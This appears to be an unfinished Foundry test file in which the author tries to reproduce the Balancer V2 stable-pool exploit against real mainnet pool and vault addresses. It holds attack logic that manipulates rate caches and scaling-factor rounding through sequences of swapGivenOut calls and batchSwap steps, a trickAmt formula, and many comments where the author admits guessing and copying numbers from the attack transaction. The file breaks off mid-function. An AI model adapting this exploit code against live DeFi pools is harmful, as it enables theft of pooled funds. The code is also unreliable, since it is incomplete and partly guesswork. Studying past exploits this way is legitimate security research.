// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import { Test, console } from "forge-std/Test.sol";
// import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { IAsset } from "@balancer-labs/v2-interfaces/contracts/vault/IAsset.sol";
import "@balancer-labs/v2-interfaces/contracts/vault/IVault.sol";
import "@balancer-labs/v2-solidity-utils/contracts/helpers/ScalingHelpers.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/FixedPoint.sol";
import "@balancer-labs/pool-stable/contracts/StableMath.sol";
import "@balancer-labs/v2-interfaces/contracts/solidity-utils/misc/IWETH.sol";

import { BalancerAttackerTwo } from "./BalancerAttackerTwo.sol";

// interface IVault {
//     function getPoolTokens(bytes32 poolId) external view returns (
//             IERC20[] memory tokens,
//             uint256[] memory balances,
//             uint256 lastChangeBlock
//     );
//     function getPool(bytes32 poolId) external view returns (address, uint8);
//     function batchSwap(
//         SwapKind kind,
//         BatchSwapStep[] memory swaps,
//         IAsset[] memory assets,
//         FundManagement memory funds,
//         int256[] memory limits,
//         uint256 deadline
//     )
//         external
//         payable
//         returns (int256[] memory assetDeltas);
// }

interface IBalancerPool {
    function getScalingFactors() external view returns (uint256[] memory);
    function updateTokenRateCache(IERC20 token) external;
    function getAmplificationParameter() external view returns (uint256, bool, uint256);
    function totalSupply() external view returns (uint256);
    function getActualSupply() external view returns (uint256);
    function getPoolId() external view returns (bytes32);
    function getBptIndex() external view returns (uint256);
    function getRateProviders() external view returns (address[] memory);
    function getSwapFeePercentage() external view returns (uint256);
    function getRate() external view returns (uint256);
    function getLastJoinExitData() external view returns (uint256, uint256);
}

//forge test --match-path test/Balancer/BalancerHack.t.sol -vvvv > forge_output.log 2>&1
contract BalancerAttack {

    using FixedPoint for uint256;

    address pool =  0xDACf5Fa19b1f720111609043ac67A9818262850c;
    address balancerV2 = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    IWETH weth = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    constructor() {

        BalancerAttackerTwo balancerAttackTwo = new BalancerAttackerTwo(weth);

        console.log('Start.'); // on-chain log
        console.log(IBalancerPool(pool).getRate());

        bytes32 poolId = IBalancerPool(pool).getPoolId();
        uint256 bptIndex = IBalancerPool(pool).getBptIndex(); // index of pool's own LP token in the tokens array

        (IERC20[] memory tokens, uint256[] memory balances, uint256 lastChangeBlock) = IVault(balancerV2).getPoolTokens(poolId);
        for (uint i = 0; i < tokens.length; i++) {
            console.log(address(tokens[i]));
            tokens[i].approve(balancerV2, type(uint256).max);
        }

        uint256[] memory sF = IBalancerPool(pool).getScalingFactors();
        for (uint i =0; i< sF.length; i++) {
            console.log('sF:', sF[i]);
        }

        address[] memory rateProviders = IBalancerPool(pool).getRateProviders(); // is the loop the only reason we get rate providers? I think so

        for (uint i =0; i< rateProviders.length; i++) {
            // console.log('RateProvider:', rateProviders[i]);
            if (rateProviders[i] != address(0)) {
                IBalancerPool(pool).updateTokenRateCache(tokens[i]); // Not totally sure why this is called here so early...
                // ok so even in the contract code it mentions "This function depends on `getRate` via the rate provider, which may be calculated incorrectly in the middle of a
                //join or an exit because the state of the pool could be out of sync with the state of the Vault" I think thats relating specifically to the state of the pool chaning during a join/exit but is this also insinuating the rates can become out of sync during any transaction? is that the cause?
            }
        }

        uint256[] memory sF_after = IBalancerPool(pool).getScalingFactors();
        uint256 trickIndex = 69;
        uint256 trickRate = 67;

        for (uint i =0; i< sF_after.length; i++) {
            if (sF_after[i] != sF[i]) { // I think this is the crux of the attack, the scaling factor changes after calling updateTokenRateCache <--- NOPE (although scaling in general does for the swap math)
                trickIndex = i;         // unsure if it should be != or specifily larger than sF[i]
                trickRate = sF[i];      
            }
        }
        console.log('TrickIndex:', trickIndex); // I dont think its just this logic like the later attack tx's have pool's where mutliple tokens have a sF (!=1e18) so I dont think its just assigning whatever index of the token that has a !=1e18 SF
        console.log('TrickRate:', trickRate);

        (uint256 currentAmp,,) = IBalancerPool(pool).getAmplificationParameter();

        uint256 nonTrickIndex = 0; // NO CLUE WHY OR HOW THIS INDEX IS CHOSEN
        /*^^ ok I've done a bit more work and  I think a few things. so the LP token can't be either so that gets eliminated (I'm assumming
        that's the reason for the getBPTIndex() call at the start). Then, its a bit more obvious for this pool, the trickIndex is the one with
        the scaling Factor, and the nonTrick is the token with standard 1e18 (no sF). So i gotta add logic to select them as such. I'm not yet
        sure how they handle pools where both tokens have sF - a quick scan through the follow up attacks definitly involve a situation like that.
        Maybe its the larger sF value becomes the trick? Not sure yet, I'll revisit
        */


        console.log('NonTrickIndex:', nonTrickIndex);
        console.log('currentAmp:', currentAmp);

        uint256 swapFeePercent = IBalancerPool(pool).getSwapFeePercentage();
        console.log('swapFeePercent:', swapFeePercent);

        uint256 rate = IBalancerPool(pool).getRate(); // has increased since start
        console.log('Rate:', rate);

        (tokens, balances, lastChangeBlock) = IVault(balancerV2).getPoolTokens(poolId); // not really sure why this gets called again. Pretty sure the balances don't change or anything so ya idk

        // for (uint i =0; i< balances.length; i++) {
        //     console.log('Balance:', balances[i]);
        // }
        //     // uint256 tS = 11882638644986383885507; // no idea where this comes from - taking from tx for now
            uint256 actualSupply = IBalancerPool(pool).getActualSupply(); // oh I see - wait I DONT see. I though this was 'ts" but its slightly different
        console.log('Actual Supply:', actualSupply);
        //actual Supply: 11847097352927601082261 
        //ts: 11882638644986383885507 <--- REAL/ TARGET TS VALUE
        //ts: 12171087849008052077151

        // uint256 tS = actualSupply * trickRate / rate; //AAHHHHHHHH
        uint256 tS = 11882638644986383885507; // I HAVE NO IDEA HOW THIS IS CALCULATED OR WHY ITS DIFFERENT THAN ACTUAL SUPPLY

        // uint256 test = _downscaleDown(actualSupply, rate); // no this isnt it WHAT THE HELL
        // console.log('test:', test);

        /* OK so, 11882638644986383885507 / 11847097352927601082261 = ~1.003%
        and interestingly, trickRate - rate = 1058109553424427048 - 1027347668920808516 = 0.03 ET... wait nvm thought I had something there
        */
        // uint256 tS = actualSupply * (trickRate - rate)  /1e18;

        console.log('tS:', tS);

        console.log('Done with amts1');

        uint256 trickAmt = 17; // I ALSO HAVE NO IDEA WHERE THIS COMES FROM

        console.log('trickAmt:', trickAmt);

        console.log('Here:', address(this)); //Surely this must be the call though idk why this is even logged

        sF = IBalancerPool(pool).getScalingFactors();

        // bytes memory test = abi.encode(
        //     // BalancerAttackerTwo.calculate.selector,
        //     balances,
        //     sF,
        //     trickIndex,
        //     nonTrickIndex,
        //     trickAmt,
        //     currentAmp,
        //     swapFeePercent
        // );
        // console.logBytes(test);

        uint256 startingBalance = 67000; // WHAT??!?!? I've lost track of the plot this must have been calculated from something
        //^^^ I figured it OUt. this is computed off-chain and passed as a constructor arg

        uint256[] memory newBalances = new uint256[](2);
        newBalances[0] = startingBalance;
        newBalances[1] = startingBalance;
        uint256[] memory sF_new = new uint256[](2);
        sF_new[0] = sF[nonTrickIndex]; // token "0"
        sF_new[1] = sF[trickIndex]; // token "2"

        IAsset[] memory assets = new IAsset[](2);
        assets[0] = IAsset(address(tokens[nonTrickIndex]));
        assets[1] = IAsset(address(tokens[trickIndex]));

        uint256[] memory swapAmounts = new uint256[](90);

        uint256 tracker;
        
        for (uint i = 0; i < 90; i++) { // this seems like a pretty specific number... is this just how it was defined or was there a condition that made it stop here?
            // console.log('---- i loop ----');
            uint256 checkBal = newBalances[1];
            uint256 tokenInIndex;
            uint256 tokenOutIndex;
            uint256 amountOut;
            if (checkBal > trickAmt) {
                if (checkBal > trickAmt + 1) {
                    // console.log(' test 1 ');
                    amountOut = checkBal - trickAmt - 1;
                } else {
                    // console.log(' test 2 ');
                    amountOut = trickAmt; // or could just be checkBal - 1
                }
                tokenInIndex = 0;
                tokenOutIndex = 1;

            } else {
                if (checkBal == 1) {
                    // console.log(' test 3 ');
                    tokenInIndex = 1;
                    tokenOutIndex = 0;
                    // console.log('checkBal:', checkBal);
                    amountOut = truncateTo2SigDigits(newBalances[0]);
                    tracker++;
                    //^^^ I figured it OUt. this is computed off-chain and passed as a constructor arg
                    // console.log('amountOut:', amountOut);
                } else {
                    console.log('-- I SCREWED UP ---');
                    revert();
                }
            }
            // console.log('---- SWAP ----');
            // console.log('Iteration:', i);
            console.log('PreSwap Balances:', newBalances[0], newBalances[1]);
            console.log('TokenInIndex:', tokenInIndex);
            console.log('TokenOutIndex:', tokenOutIndex);
            console.log('AmountOut:', amountOut);
            console.log('checkBal:', checkBal);
            try balancerAttackTwo.swapGivenOut(
                assets,
                newBalances,
                sF_new,
                tokenInIndex,
                tokenOutIndex,
                amountOut,
                currentAmp,
                swapFeePercent
            ) returns (uint256[] memory result) {
                newBalances = result;
                swapAmounts[i] = amountOut;
            } catch Error(string memory reason) {
                // This will catch revert reasons from `revert("reason")`
                console.log("--- REVERT ---", reason);
                amountOut = amountOut * 90 / 100; // reduce by 10% and try again
                console.log('Reduced AmountOut:', amountOut);
                try balancerAttackTwo.swapGivenOut(
                    assets,
                    newBalances,
                    sF_new,
                    tokenInIndex,
                    tokenOutIndex,
                    amountOut,
                    currentAmp,
                    swapFeePercent
                ) returns (uint256[] memory result) {
                    newBalances = result;
                    swapAmounts[i] = amountOut;
                } catch Error(string memory reason) {
                    console.log("--- REVERT AGAIN ---", reason);
                    amountOut = amountOut * 90 / 100; // reduce by another 10% and try again
                    console.log('Reduced AmountOut:', amountOut);
                    try balancerAttackTwo.swapGivenOut( // I think its just this 3? It might just be a loop though but looking at various Tx's I don't think it ever reaches this third Try, or even goes past
                        assets,
                        newBalances,
                        sF_new,
                        tokenInIndex,
                        tokenOutIndex,
                        amountOut,
                        currentAmp,
                        swapFeePercent
                    ) returns (uint256[] memory result) {
                        newBalances = result;
                        swapAmounts[i] = amountOut;
                    } catch Error(string memory reason) {
                        console.log("--- REVERT YET AGAIN ---", reason);
                    } catch (bytes memory lowLevelData) {
                        console.logBytes(lowLevelData);
                    }
                }
            }
        }
        console.log('Swap iterations:', tracker); // I GOT IT the loop count is passed in constructor arg
        // for (uint i =0; i< swapAmounts.length; i++) {
        //     console.log('Swap Amounts:', swapAmounts[i]);
        // }

        // console.log('Final Balances:', newBalances[0], newBalances[1]);
        

        // IVault.SwapKind kind = IVault.SwapKind.GIVEN_OUT;
        
        // uint256[] memory targetVals = new uint256[](2);

        // targetVals[0] = 4873132999218408001625; // this must have come from the token balances but I can't tell exactly how yet
        // targetVals[1] = 6783065423678905706961;

        // uint256 length = 11; // no clue
        // IVault.BatchSwapStep[] memory swapsRound1 = new IVault.BatchSwapStep[](length*2);

        // for (uint i =0; i< length; i++) {
        //     if (i== length-1) {
        //         targetVals[0] = 50; // ya no... no clue. whatever just doing this for now
        //         targetVals[1] = 69;
        //     }
        //     for (uint j =0; j< targetVals.length; j++) {
        //         console.log('Target Val for Swap: ', targetVals[j]);
        //     }
        //     swapsRound1[i*2] = IVault.BatchSwapStep({
        //         poolId: poolId,
        //         assetInIndex: 1,
        //         assetOutIndex: 0,
        //         amount: targetVals[0],
        //         userData: ""
        //     });
        //     swapsRound1[i*2+1] = IVault.BatchSwapStep({
        //         poolId: poolId,
        //         assetInIndex: 1,
        //         assetOutIndex: 2,
        //         amount: targetVals[1],
        //         userData: ""
        //     });

        //     // console.log(targetVals[0] % 5);
        //     // console.log(targetVals[1] % 5);
        //     if (i % 2 == 0) {
                
        //         targetVals[1] = _downscaleDown(targetVals[1], 1e20);
        //     } else {
        //         targetVals[1] = _downscaleUp(targetVals[1], 1e20);
        //     }

        //     if ((i % 2) % 2 == 0) {
        //         targetVals[0] = _downscaleUp(targetVals[0], 1e20);
        //         // targetVals[1] = _downscaleDown(targetVals[1], 1e20);
        //     } else {
        //         targetVals[0] = _downscaleDown(targetVals[0], 1e20);
                
        //     }
        //     if (i == length -3) {
        //         targetVals[0] = 4873; //whatever the above logic results in this being 4874 which breaks the whole swap.
        //     }
        //     /* Honestly I've looked at this for so long I can't for the life of me figure out the condition for the downscales to up vs down.
        //     This is as close as I can get it but still not every step matches perfectly. The targetVals[1] (0xf1C9..) especially seems to have a very inconsistent pattern.
        //     I've tried so many patterns I CANT DO IT.Some steps don't match exactly but whatever this worked. Also I know some of the above is super manipuulted and frankly dumnb ok IDK
        //     */
        // }

        // IVault.BatchSwapStep[] memory swapsRound2 = new IVault.BatchSwapStep[](swapAmounts.length);

        // bool backwards = false;

        // for (uint i =0; i< swapAmounts.length; i++) {
        //     if (backwards) {
        //             swapsRound2[i] = IVault.BatchSwapStep({
        //                 poolId: poolId,
        //                 assetInIndex: 2,
        //                 assetOutIndex: 0,
        //                 amount: swapAmounts[i],
        //                 userData: ""
        //             });
        //     } else {
        //         swapsRound2[i] = IVault.BatchSwapStep({
        //             poolId: poolId,
        //             assetInIndex: 0,
        //             assetOutIndex: 2,
        //             amount: swapAmounts[i],
        //             userData: ""
        //         });
        //     }
            

        //     if (swapAmounts[i] == 17) {
        //         backwards = true;
        //     } else if (backwards) {
        //         backwards = false;
        //     }
        // }
 
        // IVault.BatchSwapStep[] memory swapsRound3 = new IVault.BatchSwapStep[](9);
        // uint256 amountInRound3 = 10000; // HELP
        // for (uint i =0; i< 9; i++) {
        //     if (i > 6) {
        //         amountInRound3 = 941319322493191942754; // better beleive I've got no clue.. This must be from like remaining BPT balance or something
        //     }
        //     // console.log('Round3 Amount In:', amountInRound3);
        //     if (i % 2 == 0) {
        //         swapsRound3[i] = IVault.BatchSwapStep({
        //             poolId: poolId,
        //             assetInIndex: 0,
        //             assetOutIndex: 1,
        //             amount: amountInRound3,
        //             userData: ""
        //         });
        //     } else {
        //         swapsRound3[i] = IVault.BatchSwapStep({
        //             poolId: poolId,
        //             assetInIndex: 2,
        //             assetOutIndex: 1,
        //             amount: amountInRound3,
        //             userData: ""
        //         });
        //     }
        //     amountInRound3 = _upscale(amountInRound3, 1e21);
        // }

        // uint256 finalSize = swapsRound1.length + swapsRound2.length + swapsRound3.length;
        // IVault.BatchSwapStep[] memory allSwaps = new IVault.BatchSwapStep[](finalSize);
        // uint256 k = 0;
        // for (uint i = 0; i < swapsRound1.length; i++) {
        //     allSwaps[k++] = swapsRound1[i];
        // }
        // for (uint i = 0; i < swapsRound2.length; i++) {
        //     allSwaps[k++] = swapsRound2[i];
        // }
        // for (uint i = 0; i < swapsRound3.length; i++) {
        //     allSwaps[k++] = swapsRound3[i];
        // }
        
        // IAsset[] memory assets = new IAsset[](3);
        // for (uint i =0; i< tokens.length; i++) {
        //     assets[i] = IAsset(address(tokens[i]));
        // }
        // // for (uint i =0; i < assets.length; i++) {
        // //     console.log('Asset:', address(assets[i]));
        // // }

        // IVault.FundManagement memory funds = IVault.FundManagement({
        //     sender: address(this),
        //     fromInternalBalance: true,
        //     recipient: payable(address(this)),
        //     toInternalBalance: true
        // });

        // int256[] memory limits = new int256[](3);
        // limits[0] = type(int256).max; // token 0
        // limits[1] = type(int256).max; // token 1
        // limits[2] = type(int256).max; // token 2

        // uint256 deadline = block.timestamp + 20;

        // console.log('Doing Batch');
        // // uint256 test = 4873132999218408001625;
        // // test = roundTo2SigDigits(test);
        // // console.log('TEST UPSCALED:', test);
        // // console.log('DESIRED VAL: ', uint256(48731329992184080017));
        // int256[] memory results = IVault(balancerV2).batchSwap(
        //     kind,
        //     allSwaps,
        //     assets,
        //     funds,
        //     limits,
        //     deadline
        // );
        
        // for (uint i =0; i< results.length; i++) {
        //     console.log('startBalancesi', balances[i]);
        //     console.log('Asset Deltasi:', results[i]);
        // }

        // (tokens, balances, lastChangeBlock) = IVault(balancerV2).getPoolTokens(poolId);

        // for (uint i =0; i< balances.length; i++) {
        //     console.log('end__balances[i]', balances[i]);
        // }
        // console.log('poolRate0:', rate);

        // rate = IBalancerPool(pool).getRate();
        // console.log('poolRate1:', rate);

        // roundTwo();


        // for (uint i =0; i< result.length; i++) {
        //     console.log('Batch Swap Result:', result[i]);
        // }

        // //ya so this matches the initial call but holy do i have no idea where these numbers came from
        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     startingBalance - trickAmt - 1, // WHY IS THIS MINUS 1 HERE BUT THIS NOW MATCHES THE TX???
        //     currentAmp,
        //     swapFeePercent
        // );

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     trickAmt,
        //     currentAmp,
        //     swapFeePercent
        // );

        // /// ok I think this is the end of the "first round"

        // /// FOR LATER: Swap 3: Perform a reverse swap operation (1 → 0), where the amount to swap is derived by truncating the two most significant decimal digits of the current token balance in the pool, i.e., rounding down to the nearest multiple of $10^{d-2}$, where $d$ is the number of decimal digits. For example, 324,816 -> 320,000.
        // uint256 txAmount = 990000;
        // console.log('TX AMOUNT:', txAmount);
        // try balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1, // WHY IS THIS 1 NOW
        //     0,
        //     txAmount, // WHERE DOES THIS AMOUNT COME FROM
        //     currentAmp,
        //     swapFeePercent
        // ) returns (uint256[] memory result) {
        //     // Success logic
        // } catch Error(string memory reason) {
        //     // This will catch revert reasons from `revert("reason")`
        //     console.log("--- REVERT ---", reason);
        // } catch (bytes memory lowLevelData) {
        //     // This will catch custom errors or low-level reverts
        //     console.logBytes(lowLevelData);
        // }

        // txAmount = 891000;
        // console.log('TX AMOUNT:', txAmount);

        
        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     txAmount, // OK SERIOSULY WHERE TF ARE THESE COMING FROM
        //     currentAmp,
        //     swapFeePercent
        // );

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     5165, // SERIOUSLY WTF (prevBalance - trickAmt??? this doesnt seem consistent)
        //     currentAmp,
        //     swapFeePercent
        // );

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     17,
        //     currentAmp,
        //     swapFeePercent
        // );

        // ///------------------------------------ END OF ROUND 2 I THINK ------------------------------------
        // txAmount = (newBalances[0] / 1e4) * 1e4;
        // console.log('TX AMOUNT (THIS IS THE TRUNCATED ONE):', txAmount);
        // try balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     (newBalances[0] / 1e4) * 1e4, // truncate last 4 digits i guess is whats going on - wait why is amount in the balance of token 0...
        //     currentAmp,
        //     swapFeePercent
        // ) returns (uint256[] memory result) {
        //     // Success logic
        // } catch Error(string memory reason) {
        //     // This will catch revert reasons from `revert("reason")`
        //     console.log("--- REVERT ---", reason);
        // } catch (bytes memory lowLevelData) {
        //     // This will catch custom errors or low-level reverts
        //     console.logBytes(lowLevelData);
        // }

        // txAmount = 666000;
        // console.log('TX AMOUNT:', txAmount);

        // newBalances = balancerAttackTwo.testing(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     txAmount, //AHHHHHHHHH
        //     currentAmp,
        //     swapFeePercent
        // );

        // newBalances = balancerAttackTwo.swapGivenOut( //we're going BACK 0,1????
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     newBalances[1] - trickAmt -1, //AHHHHHHHHH - wait this just might make sense actually amount out is the balance of the outtoken. Why doesn't it just go straight to 1 rather than always need that last swap @ amountOut = trickAmt
        //     currentAmp,
        //     swapFeePercent
        // );  

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     trickAmt, 
        //     currentAmp,
        //     swapFeePercent
        // );

        // ///------------------------------------ END OF ROUND 3 I THINK ------------------------------------
        // txAmount = 550000;
        // console.log('TX AMOUNT:', txAmount);
        // try balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     txAmount, // I can't for the life of me figure out the "start round" amountIn
        //     currentAmp,
        //     swapFeePercent
        // ) returns (uint256[] memory result) {
        //     // Success logic
        // } catch Error(string memory reason) {
        //     // This will catch revert reasons from `revert("reason")`
        //     console.log("--- REVERT ---", reason);
        // }
        // txAmount = 495000;
        // console.log('TX AMOUNT:', txAmount);

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     txAmount, // Im just gonna stop commenting on this
        //     currentAmp,
        //     swapFeePercent
        // );

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     newBalances[1]-trickAmt-1,
        //     currentAmp,
        //     swapFeePercent
        // );

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     newBalances[1]-1, // do you think they input trick amount or just this? - theres gotta be a if else statement checking amount or something here
        //     currentAmp,
        //     swapFeePercent
        // );

        // ///------------------------------------ END OF ROUND I THINK ------------------------------------

        // txAmount = 410000;
        // console.log('TX AMOUNT:', txAmount);

        // try balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     txAmount, // I can't for the life of me figure out the "start round" amountIn
        //     currentAmp,
        //     swapFeePercent
        // ) returns (uint256[] memory result) {
        //     // Success logic
        // } catch Error(string memory reason) {
        //     // This will catch revert reasons from `revert("reason")`
        //     console.log("--- REVERT ---", reason);
        // }

        // //OK I GOT IT. When balance 1 goes to 1 (like the quantitiy of ONE), we swap directions. The new input amount is just the truncated balance of token 0 by like 4 digits. So like for example right above 412074 -> 410000. And they clearly have a try catch and im PRETTY SURE, the next input "try" amount is literally just 0.9 * previous input amount

        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     1,
        //     0,
        //     369000, 
        //     currentAmp,
        //     swapFeePercent
        // );
        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     newBalances[1]-trickAmt-1, 
        //     currentAmp,
        //     swapFeePercent
        // );
        // newBalances = balancerAttackTwo.swapGivenOut(
        //     newBalances,
        //     sF_new,
        //     0,
        //     1,
        //     newBalances[1]-1, 
        //     currentAmp,
        //     swapFeePercent
        // );
    //     bytes memory test =hex'00000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000000000037900000000000000000000000000000000000000000000000000000000000005c0';
    bytes memory test = hex'00000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000000000037900000000000000000000000000000000000000000000000000000000000005c0';
       uint256[] memory result = abi.decode(
            test,
            (uint256[])
        );
        console.log('REQUIRED OUTPUT:');
        for (uint i =0; i< result.length; i++) {
            console.log('Result:', result[i]);
        }
    }

    //they must've had some function like this - or im overcomplicating and its just a balancer downscale or smth but idk with the change in sig figs as the balance gets lower i think there may have been a helper function
    function truncateTo2SigDigits(uint256 value) internal pure returns (uint256) {
    if (value < 100) return value; // Already 2 digits or less

    uint256 digits = 0;
    uint256 temp = value;
    while (temp >= 100) { // counts to 2 sig figs (i.e. 99 or less)
        temp /= 10;
        digits++;
    }
    // digits is now the number of digits after the first two
    uint256 factor = 10 ** digits;
    return (value / factor) * factor;
    }

    function roundTwo() internal {
        console.log('----- ROUND TWO -----');

        address pool = 0x93d199263632a4EF4Bb438F1feB99e57b4b5f0BD;
        console.log('Start');

        bytes32 poolId = IBalancerPool(pool).getPoolId();
        uint256 bptIndex = IBalancerPool(pool).getBptIndex(); 
        (IERC20[] memory tokens, uint256[] memory balances, uint256 lastChangeBlock) = IVault(balancerV2).getPoolTokens(poolId);
        IAsset[] memory assets = new IAsset[](tokens.length);
        for (uint i = 0; i < tokens.length; i++) {
            console.log(address(tokens[i]));
            tokens[i].approve(balancerV2, type(uint256).max);
            assets[i] = IAsset(address(tokens[i]));
        }
        for (uint i =0; i< balances.length; i++) {
            console.log('Balance:', balances[i]);
        }

        uint256[] memory sF = IBalancerPool(pool).getScalingFactors();
        for (uint i =0; i< sF.length; i++) {
            console.log('sF:', sF[i]);
        }

        address[] memory rateProviders = IBalancerPool(pool).getRateProviders();

        for (uint i =0; i< rateProviders.length; i++) {
            if (rateProviders[i] != address(0)) {
                IBalancerPool(pool).updateTokenRateCache(tokens[i]); 
            }
        }

        uint256 trickIndex;
        uint256 trickRate;
        uint256 nonTrickIndex;


        for (uint i =0; i< sF.length; i++) { // from what I can tell from other transactions, if there are two sF's larger than 1e18, the trickIndex is the LARGER of the two
            if (sF[i] > trickRate) { 
                trickIndex = i;         
                trickRate = sF[i];      
            }
        }

        console.log('TrickIndex:', trickIndex);
        console.log('TrickRate:', trickRate);
        (uint256 currentAmp,,) = IBalancerPool(pool).getAmplificationParameter(); // calls it here specifially as per the hack tx

        for (uint i =0; i< tokens.length; i++) { // could use sF.length or even providers.length its all the same
            if (i != trickIndex && i != bptIndex) {
                nonTrickIndex = i;
            }
        }

        console.log('NonTrickIndex:', nonTrickIndex); // not sure if theres a reason why the amp is called in between the trickIndex and nonTrickIndex. Am I missing something here?
        console.log('currentAmp:', currentAmp);

        uint256 swapFeePercent = IBalancerPool(pool).getSwapFeePercentage();
        console.log('swapFeePercent:', swapFeePercent);

        uint256 rate = IBalancerPool(pool).getRate();
        console.log('Rate:', rate);

        (,balances,) = IVault(balancerV2).getPoolTokens(poolId); // still not really sure why this gets called a second time. Maybe just "incase"?

        // for (uint i =0; i< balances.length; i++) {
        //     console.log('Balance:', balances[i]);
        // }

        uint256 actualSupply = IBalancerPool(pool).getActualSupply();
        console.log('actual Supply:', actualSupply);

        uint256 ts = _upscale(actualSupply, 1003e15); // hahaha I have ZERO clue
        console.log('tS:', ts); // what even is tS? trickSupply? totalSupply? I swear this isn't even used anywhere
        // console.log('Target: ', uint256(6846019253517852539419));


        //Ok I finally figured out the trickAmt. Admittedly I got this from another analysis article I don't really understand where it came from.
        uint256 trickAmt = 1e18 / (trickRate - 1e18); // I guess the 1e18 is actually the sF so we're converting to the token difference so like x(rate) = y(rate)?
        console.log('trickAmt:', trickAmt);

        uint256 test = balances[bptIndex] / ts;
        console.log('test:', test);

        console.log('Done with amts1');// ok there clearly has to be some serious calculations between the tS and this to find the trickAmt and all that swapCalldata

        console.log('Here:', address(this)); // still not really sure the point of this

        (IVault.BatchSwapStep[] memory swapsRound1, uint256[] memory newBalances) = generateAmts1(balances, tokens, sF, trickIndex, nonTrickIndex, bptIndex, currentAmp, swapFeePercent, poolId);

        uint256[] memory round2balances = new uint256[](2);
        round2balances[0] = newBalances[nonTrickIndex];
        round2balances[1] = newBalances[trickIndex];

        uint256[] memory round2SF = new uint256[](2);
        round2SF[0] = sF[nonTrickIndex];
        round2SF[1] = sF[trickIndex];

        ( IVault.BatchSwapStep[] memory swapsRound2 ) = generateAmts2(round2balances, round2SF, 0,1, trickAmt, currentAmp, swapFeePercent, assets);

        // BalancerAttackerTwo  balancerAttackTwo = new BalancerAttackerTwo();

        // balancerAttackTwo.testing(round2balances, round2SF, 0,1,1,currentAmp, swapFeePercent); // just a test call to make sure the generated amts1 balances are correct

        // IAsset[] memory assets = new IAsset[](3);
        // for (uint i = 0; i< tokens.length; i++) {
        //     assets[i] = IAsset(address(tokens[i]));
        // }

        // IVault.SwapKind kind = IVault .SwapKind.GIVEN_OUT;

        // IVault.FundManagement memory funds = IVault.FundManagement({
        //     sender: address(this),
        //     fromInternalBalance: false,
        //     recipient: payable(address(this)),
        //     toInternalBalance: false
        // });

        // int256[] memory limits = new int256[](3);
        // for (uint i =0; i< limits.length; i++) {
        //     limits[i] = type(int256).max;
        // }

        // uint256 deadline = block.timestamp + 20;

        // int256[] memory results = IVault(balancerV2).batchSwap(
        //     kind,
        //     swapsRound1,
        //     assets,
        //     funds,
        //     limits,
        //     deadline
        // );


    }

    // theres gotta be something like this. WHAT ELSE COULD "Done with amts1" MEAN - and why did they use a whole other contract for the "round2" of swaps?
    function generateAmts1(uint256[] memory balances, IERC20[] memory tokens, uint256[] memory sF, uint256 trickIndex, uint256 nonTrickIndex, uint256 bptIndex, uint256 currentAmp, uint256 swapFeePercent, bytes32 poolId) internal returns(IVault.BatchSwapStep[] memory, uint256[] memory) {
        // uint256 length = 12; // no clue
        uint256 maxSwaps = 50; 
        IVault.BatchSwapStep[] memory swapsRound1 = new IVault.BatchSwapStep[](maxSwaps);


        uint256 balance = balances[0];
        uint256 amount;
        // for (uint i =0; i< 10; i++) {
        //     amount = _upscale(balance, 99e16) - 99e9;
        //     console.log('Amount:', amount);
        //     balance-= amount;
            
        // }// wow ok I thought we'd have to replicate the swap math like in the other contract for round2. Turns out the swapLogic with the BPT is a bit of headache. I'm very happy i realized the math for this.
        //I guess since this phase is for token-> BPT, its just a matter of reducing the balance of the token.
        // On second thought I don't understand. We're specifying amountOut of BPT not amountIn of token. I guess this is just an approximation??? I idk
        uint256 amountOut = type(uint256).max;
        uint i=0;

        while (amountOut !=1) {
             

            // console.log('trickBalance:', balances[trickIndex]);
            // console.log('nonTrickBalance:', balances[nonTrickIndex]);

            // uint256 amountOut = _downscaleDown(balances[trickIndex],1e20); // no clue
            // console.log('AmountOut:', amountOut);
            amountOut = _upscale(balances[trickIndex], 99e16) - 99e9;
            if (amountOut < 100 ) {
                amountOut+=1; // I swear this is the logic idk if im just cheating
            }
            
            // if (amountOut )
            // console.log('AmountOut:', amountOut);

            if (amountOut != 1 ) {
            balances[trickIndex] -= amountOut;
           
            swapsRound1[i*2] = IVault.BatchSwapStep({
                poolId: poolId,
                assetInIndex: trickIndex,
                assetOutIndex: bptIndex,
                amount: amountOut,
                userData: ""
            });

            }

            
            

            amountOut = _upscale(balances[nonTrickIndex], 99e16) - 99e9;
            if (amountOut < 100 ) {
                amountOut+=1; // I swear this is the logic idk if im just cheating
